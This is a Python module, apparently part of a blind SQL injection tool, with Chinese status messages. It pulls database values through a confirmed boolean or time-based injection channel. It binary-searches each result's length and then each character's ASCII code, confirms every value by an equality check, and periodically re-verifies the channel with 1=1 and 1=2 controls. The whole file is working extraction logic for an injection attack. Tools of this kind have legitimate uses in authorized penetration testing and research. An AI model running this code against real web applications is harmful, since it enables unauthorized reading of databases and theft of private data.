"""Optional scalar extraction over a previously confirmed truth channel."""

from __future__ import annotations

import time
from typing import List, Optional

from .client import HttpClient
from .models import (
    ExtractionResult,
    Finding,
    InjectionType,
    RequestRecord,
    Target,
    Wrapper,
)
from .oracles import normalize_ws, truncate, visible_text
from .payloads import (
    ascii_equals_condition,
    ascii_condition,
    is_null_condition,
    length_condition,
    length_equals_condition,
    length_valid_condition,
    mysql_if,
)
from .runner import ProbeAborted, ProbeRunner

CHECK_EVERY = 16
PRINTABLE_LOW = 32
PRINTABLE_HIGH = 126


class ExtractionError(Exception):
    """The channel cannot currently support any further inference."""


class ExpressionRejected(ExtractionError):
    """Even a known-true expression was rejected: unusable SQL expression."""


class Evaluator:
    """Ask one boolean SQL predicate and turn the observation into True/False."""

    def __init__(
        self,
        client: HttpClient,
        target: Target,
        finding: Finding,
        *,
        sleep_seconds: float = 2.0,
        limit: int = 7000,
    ):
        if finding.wrapper is None or finding.oracle is None:
            raise ValueError("该注入类型不能用于布尔/时间取值")
        self.client = client
        self.target = target
        self.finding = finding
        self.wrapper: Wrapper = finding.wrapper
        self.oracle = finding.oracle
        self.time_mode = finding.oracle.kind == "time"
        self.sleep_seconds = float(sleep_seconds)
        self.evidence: List[RequestRecord] = []
        self.runner = ProbeRunner(client, target, self.evidence, limit=limit)
        self.questions = 0

    def _payload(self, condition: str) -> str:
        if self.time_mode:
            return self.wrapper.render(mysql_if(condition, self.sleep_seconds))
        return self.wrapper.render(condition)

    def ask(self, condition: str, role: str = "取值条件") -> bool:
        payload = self._payload(condition)
        for suffix in ("", "（歧义重试一次）"):
            try:
                view, record = self.runner.get(role + suffix, payload)
            except ProbeAborted as exc:
                raise ExtractionError(str(exc)) from exc
            verdict = self.oracle.classify(view, condition)
            record.decision = self.oracle.decision(verdict)
            if self.time_mode:
                record.decision += "（%.3fs）" % view.elapsed
                record.snippet = "耗时 %.3fs" % view.elapsed
            elif verdict in ("true", "false"):
                record.snippet = truncate(visible_text(view))
            if verdict in ("true", "false"):
                self.questions += 1
                return verdict == "true"
        # An ambiguous observation gets one retry. It is never interpreted as false.
        detail = (
            "条件的真/假无法判定（%s）；可能是页面不稳定、表达式出错或响应超出已校准的原型"
            % self.oracle.decision(verdict)
        )
        if role.startswith("取值：检查"):
            raise ExpressionRejected(detail)
        raise ExtractionError(
            "条件的真/假无法判定（%s）；可能是页面不稳定、表达式出错或响应超出已校准的原型"
            % self.oracle.decision(verdict)
        )

    def check_channel(self) -> None:
        if not self.ask("1=1", "通道校验：真控 1=1"):
            raise ExtractionError("通道校验失败：已知真条件 1=1 没有得到真响应")
        if self.ask("1=2", "通道校验：假控 1=2"):
            raise ExtractionError("通道校验失败：已知假条件 1=2 没有得到假响应")


class Extractor:
    def __init__(
        self,
        client: HttpClient,
        target: Target,
        finding: Finding,
        *,
        sleep_seconds: float = 2.0,
        max_length: int = 256,
        progress=None,
        check_every: int = CHECK_EVERY,
    ):
        if getattr(finding.oracle, "kind", "") == "time":
            # Always use the delay that calibrated this channel, not a new default.
            sleep_seconds = finding.oracle.sleep_seconds
        self.evaluator = Evaluator(
            client,
            target,
            finding,
            sleep_seconds=sleep_seconds,
            limit=max(500, 24 * max_length + 300),
        )
        self.max_length = max_length
        self.progress = progress or (lambda message: None)
        self.check_every = max(1, check_every)
        self._last_check = 0

    def _checkpoint(self, force: bool = False) -> None:
        if force or self.evaluator.questions - self._last_check >= self.check_every:
            self.evaluator.check_channel()
            self._last_check = self.evaluator.questions

    def extract(self, expression: str, *, max_length: Optional[int] = None) -> ExtractionResult:
        # Only trim the outside: collapsing inner whitespace would alter SQL
        # string literals (for example 'a  b') and change the requested value.
        expression = expression.strip()
        max_length = self.max_length if max_length is None else max_length
        result = ExtractionResult(expression=expression)
        if not expression:
            result.kind = "error"
            result.reason = "SQL 表达式不能为空"
            return result
        if max_length < 1:
            result.kind = "error"
            result.reason = "长度上限必须至少为 1"
            return result
        if self.evaluator.time_mode:
            self.progress("当前是时间盲注通道：每问一个条件都可能等待休眠，提取较慢。")
        chars: List[str] = []
        ask = self.evaluator.ask
        try:
            self._checkpoint(force=True)
            self.progress("正在检查表达式是否为 NULL 以及是否可求值…")
            try:
                is_null = ask(is_null_condition(expression), "取值：检查 NULL")
            except ExpressionRejected as exc:
                result.kind = "error"
                result.reason = "无法判断 SQL 表达式结果（可能是语法/类型错误或子查询不匹配）：%s" % exc
                return result
            if is_null:
                result.kind = "null"
                result.complete = True
                result.reason = "SQL 表达式的结果是 NULL"
                self._checkpoint(force=True)
                return result
            try:
                valid = ask(length_valid_condition(expression), "取值：检查可求值长度")
            except ExpressionRejected as exc:
                result.kind = "error"
                result.reason = "SQL 表达式未能返回可读取长度的标量值（可能是语法/类型错误或子查询不匹配）：%s" % exc
                return result
            if valid:
                pass
            else:
                result.kind = "error"
                result.reason = "SQL 表达式未能返回可读取长度的标量值（可能是语法/类型错误或子查询不匹配）"
                return result

            self.progress("正在二分查找结果长度（上限 %d）…" % max_length)
            if ask(length_equals_condition(expression, 0), "取值：检查长度是否 0"):
                self._checkpoint(force=True)
                result.kind = "empty"
                result.complete = True
                result.value = ""
                result.reason = "SQL 表达式返回空字符串"
                return result
            if ask(length_condition(expression, max_length), "取值：检查是否超过长度上限"):
                result.kind = "incomplete"
                result.reason = "结果长度超过上限 %d，未继续提取；可用更大的 --max-length 重试" % max_length
                return result
            lo, hi = 0, max_length
            # Invariant: LENGTH > lo, and LENGTH <= hi.
            while hi - lo > 1:
                mid = (lo + hi) // 2
                if ask(length_condition(expression, mid), "取值：长度二分 > %d" % mid):
                    lo = mid
                else:
                    hi = mid
                self._checkpoint()
            length = hi
            if not ask(length_equals_condition(expression, length), "取值：确认长度等于 %d" % length):
                raise ExtractionError("长度 %d 未能通过等值复核；不输出不可靠的结果" % length)
            result.reason = "已还原 %d 个字符" % length
            for position in range(1, length + 1):
                self.progress("正在提取第 %d/%d 个字符…" % (position, length))
                # Invariant: byte value in [0, lo] is false, in (hi, 255] is impossible.
                low, high = -1, 255
                while high - low > 1:
                    mid = (low + high) // 2
                    if ask(ascii_condition(expression, position, mid),
                           "取值：第 %d 字符 ASCII > %d" % (position, mid)):
                        low = mid
                    else:
                        high = mid
                    self._checkpoint()
                code = high
                if not ask(ascii_equals_condition(expression, position, code),
                           "取值：确认第 %d 字符 ASCII = %d" % (position, code)):
                    raise ExtractionError(
                        "第 %d 个字符（ASCII %d）未能通过等值复核；已停止并保留此前提取的前缀"
                        % (position, code)
                    )
                if code < PRINTABLE_LOW or code > PRINTABLE_HIGH:
                    result.kind = "incomplete"
                    result.value = "".join(chars)
                    result.reason = (
                        "第 %d 个字节的 ASCII 码为 %d，不是可打印 ASCII；已停止并保留此前提取的前缀"
                        % (position, code)
                    )
                    return result
                chars.append(chr(code))
                result.value = "".join(chars)
            self._checkpoint(force=True)
            result.complete = True
            result.kind = "text"
            result.value = "".join(chars)
            return result
        except ExtractionError as exc:
            result.kind = "incomplete"
            result.value = "".join(chars)
            result.complete = False
            result.reason = str(exc)
            return result
        finally:
            result.requests = self.evaluator.runner.count
